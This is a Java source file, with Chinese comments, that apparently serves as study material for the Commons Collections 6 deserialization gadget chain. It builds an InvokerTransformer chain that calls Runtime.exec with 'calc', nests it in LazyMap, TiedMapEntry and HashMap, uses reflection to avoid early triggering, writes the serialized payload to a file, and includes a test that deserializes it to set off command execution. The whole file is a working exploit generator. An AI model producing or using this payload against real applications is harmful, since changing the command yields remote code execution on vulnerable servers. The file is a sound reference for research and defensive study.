package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.junit.Test;

import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class CC6 {
    public static void main(String[] args) throws Exception {
        // 1. 构造命令执行的 Transformer 链
        //    这条链最终会执行：Runtime.getRuntime().exec("open /System/Applications/Calculator.app")
        // 1. 创建ChainedTransformer链
        Transformer[] transformerArray = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformerArray);
// 2. 创建LazyMap对象
        LazyMap lazyMap = (LazyMap)LazyMap.decorate(new HashMap(), chainedTransformer);
// 3. TiedMapEntry.getValue()方法，会调用map.get()，其中将map属性设置为LazyMap对象
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, new String());
//        tiedMapEntry.getValue();
// 4. TiedMapEntry.hashCode()方法，会调用TiedMapEntry.getValue()
//        tiedMapEntry.hashCode();
// 5. 完成HashMap.hash()及HashMap.readObject()
        HashMap hashMap = new HashMap();
// 6. 解决hash提前触发问题
// 1）获取到tiedMapEntry的map属性（map属性存放的就是lazyMap）
        Field mapField = tiedMapEntry.getClass().getDeclaredField("map");
        mapField.setAccessible(true);
// 2）将map属性设置为一个空的map对象（除上面创建的lazyMap都行）
        mapField.set(tiedMapEntry,new HashMap());
// 3）执行之前的put操作，此时tiedMapEntry对象是不完整的
        hashMap.put(tiedMapEntry,"aaa");  // 将tiedMapEntry当做key存入hashMap
// 4）完成put操作后，再将其设置为lazyMap对象
        mapField.set(tiedMapEntry,lazyMap);

        serialization(hashMap);
    }

    public static void serialization(Object obj) throws Exception{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.txt"));
        oos.writeObject(obj);
        oos.close();
    }

    @Test
    public void deserialization() throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.txt"));
        ois.readObject();
    }
}